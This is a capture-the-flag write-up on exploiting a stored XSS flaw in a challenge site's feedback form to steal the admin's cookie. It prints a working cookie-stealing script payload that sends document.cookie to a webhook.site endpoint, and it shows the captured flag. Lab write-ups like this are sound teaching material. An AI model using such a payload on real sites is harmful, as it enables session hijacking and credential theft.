# Challenge `My favourite cookies` writeup

## Vulnerability
- The website is vulnerable to **Stored Cross-Site Scripting** (Stored XSS), beacuse the malicious payload is stored in the database through the feedback form and is later executed when the `admin` opens the submitted feature request.

## Where
- The vulnerability resides in the feedback form, more concretely in the `Link of the bug/feature request you want to report on` field, which is rendered unsanitized in the admin panel.

## Impact
- This vulnerability allows an attacker to execute arbitrary JavaScript code in the admin's browser whenever the admin views the feedback entry. 
- By injecting a crafted payload into the feedback form, the attacker can execute malicious scripts in the victim's browser, extract sensitive cookies belonging to the `admin`, as well as exfiltrate these cookies to a controlled server by the attacker for later retrieval and exploitation.

## NOTE
- As the admin tends to click the links provided in `bug/feature` reports, by exploiting this behavior, the attacker can execute a script that sends the admin's cookies to a controlled server (`Webhook` site).
- The flag obtained during exploitation was:
```
SSof{This_is_admin_secret_secret}
```

## Steps to reproduce
1. Open a browser in private/incognito mode to ensure a clean session.

2. Navigate to the URL: `http://ssof2526.challenges.cwte.me:25251`

3. Create a temporary endpoint to collect incoming requests using `Webhook` site (`https://webhook.site`) and get the unique URL to a bin (`https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4`) where the content of the requests performed can be observed.

4. Craft the malicious payload of the `GET` request that injects a script, that reads the admin's cookies and sends them to `Webhook` using the cookie query parameter:
```html
http://ssof2526.challenges.cwte.me:25251/?search=<script>window.open("https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/?cookie="%2Bdocument.cookie)</script>
```

5. Insert that payload into the `link` field, and click on the `Submit` button in the feedback form.

6. The website will answer with:
```
Thanks, we will now access http://ssof2526.challenges.cwte.me:25251/?search=<script>window.open("https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/?cookie="%2Bdocument.cookie)</script> and take your feedback into consideration.
```

7. Wait until the `admin` opens the feedback entry. Then, the stored XSS executes in its browser, sending their cookies to the controlled `Webhook` endpoint.

8. Now we can inspect the captured request accessing the server's dashboard:
```
https://webhook.site/#!/view/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/
```
 
9. By inspecting the corresponding `GET` request received on the `Webhook` endpoint, we can extract the admin’s `SECRET` cookie, which contains the flag as the value.
The contents are visible directly in the `GET`'s URL:
```
https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/?cookie=SECRET=SSof{This_is_admin_secret_secret}
```
 
